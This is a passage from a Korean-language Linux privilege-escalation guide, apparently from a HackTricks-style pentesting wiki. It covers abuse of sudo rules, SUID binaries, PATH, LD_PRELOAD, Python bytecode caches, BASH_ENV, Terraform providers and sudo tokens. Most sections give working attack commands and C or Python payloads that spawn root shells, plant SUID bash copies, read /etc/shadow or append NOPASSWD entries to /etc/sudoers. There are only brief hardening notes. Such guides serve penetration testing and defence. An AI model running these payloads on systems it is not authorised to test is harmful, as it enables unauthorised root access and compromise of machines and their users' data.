    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>암호 정책

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>알려진 비밀번호

환경에서 **알고 있는 비밀번호가 있다면** 해당 비밀번호를 사용해 **각 사용자로 로그인을 시도하세요** .

### <span class="translation-source-anchor" id="su-brute"></span>su 무차별 대입

많은 흔적이 남는 것을 개의치 않고 컴퓨터에 `su` 및 `timeout` 바이너리가 있다면, [su-bruteforce](https://github.com/carlospolop/su-bruteforce)를 사용해 사용자를 대상으로 무차별 대입을 시도할 수 있습니다.\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)도 `-a` 매개변수를 사용하면 사용자에 대한 무차별 대입을 시도합니다.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>쓰기 가능한 PATH 악용

### <span class="translation-source-anchor" id="path-1"></span>$PATH

$PATH의 일부 디렉터리에 **쓸 수 있는 것을 발견했다면** , 다른 사용자(이상적으로는 root)가 실행할 명령의 이름으로 **쓰기 가능한 디렉터리에 백도어를 만들어** 권한을 상승시킬 수 있습니다. 이 명령이 $PATH에서 쓰기 가능한 디렉터리보다 앞에 있는 디렉터리에서 **불러오지 않는** 경우에 해당합니다.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO 및 SUID

sudo를 사용해 특정 명령을 실행할 수 있도록 허용되어 있거나 해당 명령에 suid 비트가 설정되어 있을 수 있습니다. 다음 명령으로 확인하세요.

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

일부 **예상치 못한 명령을 사용하면 파일을 읽거나 쓰고, 심지어 명령을 실행할 수도 있습니다**.<sup>[[8]](#references)</sup> 예를 들면 다음과 같습니다.

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

sudo 설정에 따라 사용자는 비밀번호를 몰라도 다른 사용자의 권한으로 특정 명령을 실행할 수 있습니다.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

이 예시에서 사용자 `demo`는 `root` 권한으로 `vim`을 실행할 수 있습니다. root 디렉터리에 SSH 키를 추가하거나 `sh`를 호출하면 손쉽게 셸을 얻을 수 있습니다.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>sudo 스크립트의 따옴표 없는 Bash 비교

Bash에서 `[[ "$protected" == $candidate ]]`의 오른쪽은 패턴으로 처리됩니다. root 권한으로 실행될 수 있는 sudo 스크립트가 호출자가 제어할 수 있는 파일에서 `candidate` 값을 가져온다면, `prefix*`와 같은 값이 보호된 문자열의 시작 부분과 일치할 수 있습니다. 그러면 성공 경로와 오류 경로의 차이를 통해 접두사 오라클이 노출될 수 있습니다. 문자 그대로 일치시키려면 오른쪽을 따옴표로 묶으세요(`[[ "$protected" == "$candidate" ]]`). 따옴표 없는 비교를 악용할 수 있다고 판단하기 전에 실제 sudo 인수, 입력값의 출처, 그리고 관찰 가능한 분기 동작을 검토하세요. [GNU Bash 매뉴얼](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html)에 이 패턴 동작이 정의되어 있습니다.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudo에서 사용하는 PrusaSlicer 프로젝트 파일

`prusaslicer` 또는 `prusa-slicer`에 제한 없이 루트 권한으로 실행 가능한 sudo 권한이 부여되어 있고, 호출자가 슬라이스할 `.3mf` 프로젝트를 선택할 수 있다면 검토가 필요합니다. 프로젝트에는 G-code를 내보낼 때 실행되는 후처리 스크립트가 포함될 수 있습니다. 조작된 프로젝트는 PrusaSlicer 2.6.1 이하에서 명령을 실행할 수 있습니다([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). 권한 경계에 도달할 수 있다고 결론 내리기 전에 실제 적용되는 sudo 규칙, 바이너리 버전과 공급업체 패치, 프로젝트 출처, 그리고 해당 내보내기 경로가 실행되는지 확인하세요. 프로젝트 인수를 고정하거나 `NOEXEC` 정책이 실제로 적용되면 결과가 달라질 수 있습니다. 슬라이서가 설치되어 있다는 사실만으로 권한 상승 경로가 확인되는 것은 아닙니다.

### SETENV

이 지시문을 사용하면 무언가를 실행하는 동안 사용자가 **환경 변수를 설정**할 수 있습니다.

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

**HTB 머신 Admirer를 기반으로 한** 이 예제는 스크립트를 루트 권한으로 실행하는 동안 임의의 Python 라이브러리를 로드하는 **PYTHONPATH 하이재킹**에 **취약했습니다** .

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>sudo에서 허용된 Python 가져오기에서 쓰기 가능한 `__pycache__` / `.pyc` 파일 악용

**sudo에서 허용된 Python 스크립트**가 패키지 디렉터리에 **쓰기 가능한 `__pycache__`** 가 있는 모듈을 가져오는 경우, 캐시된 `.pyc` 파일을 바꿔 다음 가져오기 때 권한이 높은 사용자 권한으로 코드를 실행할 수 있습니다.<sup>[[30]](#references)</sup>

- 작동 원리:
  - CPython은 바이트코드 캐시를 `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>에 저장합니다.
  - 인터프리터는 **헤더** (매직 값 + 소스와 연결된 타임스탬프/해시 메타데이터)를 검증한 다음, 그 헤더 뒤에 저장된 마샬링된 코드 객체를 실행합니다.
  - 디렉터리에 쓰기 권한이 있어 캐시 파일을 **삭제하고 다시 만들** 수 있다면, 루트 소유이지만 쓰기 불가능한 `.pyc` 파일도 교체할 수 있습니다.
- 일반적인 경로:
  - `sudo -l`에 루트 권한으로 실행할 수 있는 Python 스크립트 또는 래퍼가 표시됩니다.
  - 해당 스크립트는 `/opt/app/`, `/usr/local/lib/...` 등에서 로컬 모듈을 가져옵니다.
  - 가져온 모듈의 `__pycache__` 디렉터리는 사용자 또는 모든 사용자가 쓸 수 있습니다.

간단한 열거:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

권한이 높은 스크립트를 확인할 수 있다면 가져오는 모듈과 해당 모듈의 캐시 경로를 찾으세요:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

악용 절차:

1. sudo에서 허용된 스크립트를 한 번 실행해 Python이 아직 없다면 정상적인 캐시 파일을 만들도록 합니다.
2. 정상 `.pyc` 파일에서 처음 16바이트를 읽어 변조한 파일에 재사용합니다.
3. 페이로드 코드 객체를 컴파일하고 `marshal.dumps(...)`로 직렬화한 뒤, 원래 캐시 파일을 삭제하고 원래 헤더와 악성 바이트코드로 파일을 다시 만듭니다.
4. sudo가 허용된 스크립트를 다시 실행해 가져오기 과정에서 페이로드가 root 권한으로 실행되게 합니다.

중요 사항:

- 원래 헤더를 재사용하는 것이 핵심입니다. Python은 바이트코드 본문이 실제로 소스와 일치하는지가 아니라, 캐시 메타데이터를 소스 파일과 대조하기 때문입니다.
- 소스 파일은 root 소유라 쓰기 권한이 없지만, 이를 포함하는 `__pycache__` 디렉터리에는 쓰기 권한이 있는 경우 특히 유용합니다.
- `PYTHONDONTWRITEBYTECODE=1`과 `python -B`는 Python이 새 `.pyc` 파일을 쓰지 못하게 하지만, 이미 유효한 것으로 판정된 공격자가 바꿔치기한 캐시를 불러오는 것까지 막지는 **않습니다** . 핵심 경계는 권한이 낮은 사용자가 권한이 높은 사용자의 가져오기 과정에서 허용될 캐시를 바꿔치기할 수 있는지 여부입니다. Python은 캐시된 바이트코드를 불러오기 전에 타임스탬프/크기 또는 해시 메타데이터를 확인합니다. [Python 가져오기 참조 문서](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation)와 [명령줄 문서](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE)를 참조하세요.

최소 개념 증명 형태:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- 권한이 높은 Python 가져오기 경로의 디렉터리 중 권한이 낮은 사용자가 쓸 수 있는 곳이 없도록 하세요. `__pycache__`도 포함됩니다.
- 기존 `.pyc` 파일을 포함해 캐시 디렉터리의 소유권과 권한을 점검하세요. 바이트코드 쓰기를 비활성화하면 새 캐시 생성을 줄일 수 있지만, 바꿔치기할 수 있는 기존 캐시의 위험은 제거되지 않습니다.
- 쓰기 가능한 로컬 Python 모듈과 캐시 디렉터리는 root 권한으로 실행되는 쓰기 가능한 셸 스크립트나 공유 라이브러리와 똑같이 취급하세요.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>sudo env_keep로 보존된 BASH_ENV → root 셸

sudoers가 `BASH_ENV`를 보존한다면(예: `Defaults env_keep+="ENV BASH_ENV"`), 허용된 명령을 실행할 때 Bash의 비대화형 시작 동작을 이용해 임의의 코드를 root 권한으로 실행할 수 있습니다.<sup>[[24]](#references)</sup>

- 작동 원리: 비대화형 셸에서 Bash는 대상 스크립트를 실행하기 전에 `$BASH_ENV`를 평가하고 해당 파일을 불러옵니다. 많은 sudo 규칙은 스크립트나 셸 래퍼의 실행을 허용합니다. sudo가 `BASH_ENV`를 보존하면 해당 파일은 root 권한으로 불러와집니다.<sup>[[23]](#references)</sup>

- Requirements:
  - 실행할 수 있는 sudo 규칙(비대화형으로 `/bin/bash`를 실행하는 대상 또는 bash 스크립트).
  - `BASH_ENV`가 `env_keep`에 포함되어 있음(`sudo -l`로 확인).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - `BASH_ENV`(및 `ENV`)를 `env_keep`에서 제거하고, `env_reset`을 우선 사용하세요.
  - sudo에서 허용된 명령에는 셸 래퍼를 피하고 최소한의 바이너리를 사용하세요.
  - 보존된 환경 변수가 사용될 때를 대비해 sudo I/O 로깅과 경보를 고려하세요.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>보존된 HOME으로 sudo를 통해 Terraform 실행(!env_reset)

sudo가 더 높은 권한의 사용자로 Terraform을 실행하도록 허용하는 경우, `!env_reset`은 해당 규칙에서 실제로 어떤 환경 변수가 유지되는지 확인하라는 단서입니다. 호출자가 쓸 수 있는 `.terraformrc` 또는 `terraform.rc`를 실제 CLI 설정으로 간주하기 전에 유효한 `HOME` 또는 `TF_CLI_CONFIG_FILE`을 확인하세요. `provider_installation.dev_overrides` 항목은 고정된 Terraform 명령이 해당 provider를 불러오고 호출자가 선택된 디렉터리에 실행 파일을 둘 수 있는 경우에만 의미가 있습니다.<sup>[[25]](#references)</sup>

- 필수 프로바이더가 쓰기 가능한 디렉터리를 사용하도록 지정하고, 프로바이더 이름을 딴 악성 플러그인을 배치합니다(예: `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform은 Go 플러그인 핸드셰이크에 실패하지만, 종료되기 전에 페이로드를 루트 권한으로 실행하여 SUID 셸을 남깁니다.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR 재정의 + 심볼릭 링크 검증 우회

특정 sudo 규칙에서 보존하는 경우, Terraform 변수는 `TF_VAR_<name>` 환경 변수를 통해 제공할 수 있습니다. 소스 심볼릭 링크에서 **읽기**를 수행하려면 링크를 따라가 보호된 결과를 호출자가 읽을 수 있는 대상으로 복사하는 프로바이더도 필요합니다. 대상 심볼릭 링크에 **쓰기**를 수행하려면 별도로 호출자가 제어하는 대상 항목과 쓰기 시 이를 따라가는 권한 있는 프로바이더가 필요합니다. 이후 예약된 작업이 실행되는 것은 가능한 결과 중 하나일 뿐입니다. 두 경로 중 하나를 테스트하기 전에 `sudo -l`, `stat`, `readlink` 같은 읽기 전용 명령을 사용해 정확한 sudo 권한 부여 내용, 관련 `.tf` 파일, 선택된 CLI 설정, 경로 소유권을 확인하세요. `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` 같은 취약한 어휘적 검증은 심볼릭 링크를 해석하지 않습니다:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform은 심볼릭 링크를 해석하고 실제 `/root/root.txt`를 공격자가 읽을 수 있는 대상으로 복사합니다. 같은 방법으로 대상 심볼릭 링크를 미리 만들어 두면 권한이 있는 경로에도 **쓸** 수 있습니다(예: 프로바이더의 대상 경로가 `/etc/cron.d/` 안을 가리키게 설정).

### requiretty / !requiretty

일부 구형 배포판에서는 sudo가 대화형 TTY에서만 실행되도록 `requiretty`를 설정할 수 있습니다. `!requiretty`가 설정되어 있거나 해당 옵션이 없으면, 역셸, cron 작업, 스크립트와 같은 비대화형 컨텍스트에서도 sudo를 실행할 수 있습니다.

```bash
Defaults !requiretty
```

이는 그 자체로 직접적인 취약점은 아니지만, 완전한 PTY 없이 sudo 규칙을 악용할 수 있는 상황의 범위를 넓힙니다.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / 안전하지 않은 secure_path → PATH 하이재킹

`sudo -l`에 `env_keep+=PATH`가 표시되거나 `secure_path`에 공격자가 쓸 수 있는 항목(예: `/home/<user>/bin`)이 포함되어 있다면, sudo에서 허용된 대상 내부의 경로를 지정하지 않은 외부 명령이 가려질 수 있습니다.<sup>[[3]](#references)</sup> 유효한 `secure_path`가 설정되지 않은 경우도 **명령의 sudo 환경에서 호출자가 제어하는**  경로가 보존된다면 검토할 필요가 있습니다. `PATH`가 보존되는지 확인해야 합니다. 설정이 없다는 사실만으로 보존된다고 단정할 수는 없습니다. 허용된 스크립트를 실행하지 말고 읽은 다음, 정확한 RunAs 및 인수 규칙, 유효한 명령 검색 경로, 그리고 해당 명령 이름을 포함하며 더 앞에서 검색되는 쓰기 및 탐색 가능 디렉터리를 확인하세요. 인증, `NOEXEC`, 셸 내장 명령, 절대 명령 경로에 따라 결과가 달라질 수 있습니다.

- 요구 사항: 절대 경로 없이 명령(`free`, `df`, `ps` 등)을 호출하는 스크립트/바이너리를 실행하는 sudo 규칙(흔히 `NOPASSWD`)과 가장 먼저 검색되는 쓰기 가능한 PATH 항목.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>sudo 실행을 통한 경로 우회
다른 파일을 읽으려면 **이동**하거나 **심볼릭 링크**를 사용하세요. 예를 들어 sudoers 파일에 다음이 있는 경우: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

**와일드카드** (\*)를 사용하면 훨씬 더 쉽습니다:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**대응 방법**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>명령 경로를 지정하지 않은 Sudo 명령/SUID 바이너리

단일 명령에 **sudo 권한**이 부여되고 **경로를 지정하지 않은 경우**: _hacker10 ALL= (root) less_ PATH 변수를 변경해 이를 악용할 수 있습니다.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

이 기법은 **suid** 바이너리가 **경로를 지정하지 않고 다른 명령을 실행하는 경우에도 사용할 수 있습니다(이상한 SUID 바이너리의 내용을 확인하려면 항상** _**strings**_ **를 사용하세요).**

[실행할 페이로드 예시.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>명령 경로를 지정하는 SUID 바이너리

**suid** 바이너리가 **경로를 지정하여 다른 명령을 실행하는 경우**, suid 파일이 호출하는 명령과 같은 이름의 **함수를 내보내기**해 볼 수 있습니다.

예를 들어 suid 바이너리가 _**/usr/sbin/service apache2 start**_ 를 호출한다면 함수를 만들고 내보내야 합니다.

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

그러면 suid 바이너리를 호출할 때 이 함수가 실행됩니다.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>사용자 지정 SUID 복사 래퍼

소유자가 root인 SUID 유틸리티가 원본 및 대상 경로를 받으면 서로 다른 두 신뢰 경계를 넘을 수 있습니다. 인수 중 하나를 사용해 셸 명령을 구성하는 경우(예: 구성한 `cp` 명령을 `system()`에 전달하는 경우), 셸 메타문자를 통해 다른 명령이 유효 권한으로 실행될 수 있습니다. 셸을 사용하지 않고 `cp`를 안전하게 호출하더라도, 제한되지 않은 대상 경로를 이용해 `/etc/passwd`와 같은 파일에 임의의 권한 상승 쓰기를 할 수 있습니다. 래퍼의 인수 처리, 유효 UID 동작, 대상 경로 제한, 복사된 파일에 호출자가 제어하는 내용이 유지되는지 검토하세요. 일반적인 `cp` 오류나 SUID 비트만으로는 어느 쪽이든 입증되지 않습니다. 수동 테스트를 하기 전에 바이너리와 권한을 수동 변경 없이 열거하세요.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>SUID 래퍼가 실행하는 쓰기 가능한 스크립트

사용자 지정 앱에서 흔히 발생하는 잘못된 구성은 root 소유의 SUID 바이너리 래퍼가 스크립트를 실행하지만, 해당 스크립트는 권한이 낮은 사용자가 쓸 수 있는 경우입니다.

일반적인 패턴:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

`/usr/local/bin/backup.sh`를 쓸 수 있다면 페이로드 명령을 덧붙인 다음 SUID 래퍼를 실행할 수 있습니다.

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

빠른 확인:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

이 공격 경로는 `/usr/local/bin`에 포함된 "maintenance"/"backup" 래퍼에서 특히 흔합니다.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD 및 **LD_LIBRARY_PATH**

**LD_PRELOAD** 환경 변수는 표준 C 라이브러리(`libc.so`)를 포함해 다른 모든 라이브러리보다 먼저 로더가 불러올 하나 이상의 공유 라이브러리(.so 파일)를 지정하는 데 사용됩니다. 이 과정을 라이브러리 사전 로드라고 합니다.

그러나 시스템 보안을 유지하고 이 기능이 악용되는 것을 방지하기 위해, 특히 **suid/sgid** 실행 파일의 경우 시스템은 다음과 같은 조건을 적용합니다.

- 실제 사용자 ID(_ruid_)가 유효 사용자 ID(_euid_)와 일치하지 않는 실행 파일에서는 로더가 **LD_PRELOAD**를 무시합니다.
- suid/sgid 실행 파일의 경우 표준 경로에 있고 suid/sgid이기도 한 라이브러리만 사전 로드됩니다.

`sudo`를 사용해 명령을 실행할 수 있고 `sudo -l`의 출력에 **env_keep+=LD_PRELOAD** 문구가 포함되어 있다면 권한 상승이 발생할 수 있습니다. 이 구성에서는 **LD_PRELOAD** 환경 변수가 유지되어 `sudo`로 명령을 실행할 때도 인식되므로, 권한이 상승된 상태에서 임의의 코드가 실행될 가능성이 있습니다.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

**/tmp/pe.c**로 저장합니다.

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

그런 다음 다음 명령을 사용해 **컴파일합니다** .

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

마지막으로 다음을 실행해 **권한을 상승시킵니다** .

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> 공격자가 **LD_LIBRARY_PATH** 환경 변수를 제어하는 경우에도 비슷한 권한 상승 기법을 악용할 수 있습니다. 라이브러리를 검색할 경로를 제어할 수 있기 때문입니다.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID 바이너리 – .so 삽입

특이해 보이는 **SUID** 권한의 바이너리를 발견했다면, 해당 바이너리가 **.so** 파일을 제대로 로드하는지 확인하는 것이 좋습니다. 다음 명령을 실행하면 확인할 수 있습니다.<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

예를 들어 _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (해당 파일이나 디렉터리가 없습니다)"_ 와 같은 오류가 발생하면 악용될 가능성이 있음을 시사합니다.

이를 악용하려면 _"/path/to/.config/libcalc.c"_ 와 같은 C 파일을 만들고 다음 코드를 넣습니다.

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

이 코드는 컴파일하여 실행하면 파일 권한을 조작하고 권한이 상승된 셸을 실행해 권한을 높이도록 합니다.

위의 C 파일을 다음 명령으로 공유 객체(.so) 파일로 컴파일합니다.

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

마지막으로 취약한 SUID 바이너리를 실행하면 익스플로잇이 작동하여 시스템이 침해될 수 있습니다.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>공유 객체 하이재킹

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

쓰기 권한이 있는 디렉터리에서 라이브러리를 로드하는 SUID 바이너리를 찾았으니, 필요한 이름으로 해당 디렉터리에 라이브러리를 만들어 보겠습니다.

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

다음과 같은 오류가 발생한다면

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

생성한 라이브러리에 `a_function_name`이라는 함수가 있어야 한다는 뜻입니다.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io)는 공격자가 악용해 로컬 보안 제한을 우회할 수 있는 유닉스 바이너리를 엄선해 정리한 목록입니다. [**GTFOArgs**](https://gtfoargs.github.io/)는 명령에 **인수만 삽입할 수 있는** 경우를 위한 유사한 목록입니다.

이 프로젝트는 제한된 셸에서 벗어나고, 권한을 상승시키거나 상승된 권한을 유지하고, 파일을 전송하고, 바인드 셸과 리버스 셸을 실행하며, 그 밖의 사후 공격 작업을 수행하는 데 악용될 수 있는 유닉스 바이너리의 합법적인 기능을 모아 둡니다.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

`sudo -l`에 접근할 수 있다면 [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) 도구를 사용해 악용할 수 있는 sudo 규칙이 있는지 확인할 수 있습니다.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>sudo 토큰 재사용

**sudo 접근 권한**은 있지만 비밀번호가 없는 경우, **sudo 명령이 실행될 때까지 기다린 다음 세션 토큰을 탈취하여** 권한을 상승시킬 수 있습니다.<sup>[[18]](#references)</sup>

권한 상승 요구 사항:

- 이미 "_sampleuser_" 사용자로 셸을 사용 중입니다.
- "_sampleuser_" 사용자는 **`sudo`를 사용한 적이 있으며** , **지난 15분 이내에** 무언가를 실행했습니다(기본적으로 이는 암호를 입력하지 않고 `sudo`를 사용할 수 있게 해 주는 sudo 토큰의 유효 시간입니다).
- `cat /proc/sys/kernel/yama/ptrace_scope`의 결과가 0입니다.
- `gdb`에 접근할 수 있습니다(업로드할 수 있어야 합니다).

(`ptrace_scope`는 `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope`를 사용해 일시적으로 활성화하거나, `/etc/sysctl.d/10-ptrace.conf`를 수정하고 `kernel.yama.ptrace_scope = 0`으로 설정해 영구적으로 활성화할 수 있습니다.)

이러한 요구 사항이 모두 충족되면 **다음을 사용해 권한을 상승할 수 있습니다.** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **첫 번째 익스플로잇** (`exploit.sh`)은 _/tmp_ 에 `activate_sudo_token` 바이너리를 생성합니다. 이 파일을 사용해 **현재 세션에서 sudo 토큰을 활성화할 수 있습니다** (자동으로 루트 셸을 얻는 것은 아니므로 `sudo su`를 실행하세요).

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **두 번째 익스플로잇** (`exploit_v2.sh`)은 _/tmp_ 에 **루트 소유자이며 setuid가 설정된** sh 셸을 생성합니다.

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **세 번째 익스플로잇** (`exploit_v3.sh`)은 **sudoers 파일을 생성하여** **sudo 토큰을 영구적으로 만들고 모든 사용자가 sudo를 사용할 수 있게 합니다**.

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<사용자 이름>

폴더 또는 폴더 안에 생성된 파일 중 하나에 **쓰기 권한**이 있다면, [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) 바이너리를 사용해 **사용자와 PID에 대한 sudo 토큰을 생성할 수 있습니다**.\
예를 들어 _/var/run/sudo/ts/sampleuser_ 파일을 덮어쓸 수 있고 해당 사용자로 PID 1234인 셸을 사용 중이라면, 암호를 알 필요 없이 다음과 같이 **sudo 권한을 얻을 수 있습니다** .

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

`/etc/sudoers` 파일과 `/etc/sudoers.d` 안의 파일은 누가 `sudo`를 어떤 방식으로 사용할 수 있는지 설정합니다. 이 파일들은 **기본적으로 root 사용자와 root 그룹만 읽을 수 있습니다**.\
**이** 파일을 **읽을** 수 있다면 **유용한 정보를 얻을 수 있으며**, 파일을 **쓸** 수 있다면 **권한을 상승할 수 있습니다**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

쓰기 권한이 있다면 이 권한을 악용할 수 있습니다.

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

이러한 권한을 악용하는 또 다른 방법:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
